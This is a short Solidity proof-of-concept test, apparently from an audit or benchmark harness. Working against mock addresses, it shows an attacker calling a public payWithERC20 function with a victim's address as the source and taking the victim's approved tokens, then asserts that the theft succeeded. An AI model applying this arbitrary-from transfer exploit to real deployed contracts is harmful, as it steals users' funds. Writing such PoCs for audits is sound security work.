// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_406_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Victim holds tokens and approves the protocol (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Attacker exploits the public payWithERC20 with arbitrary fromAddress
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 1000e18, "theft failed");
    }
}
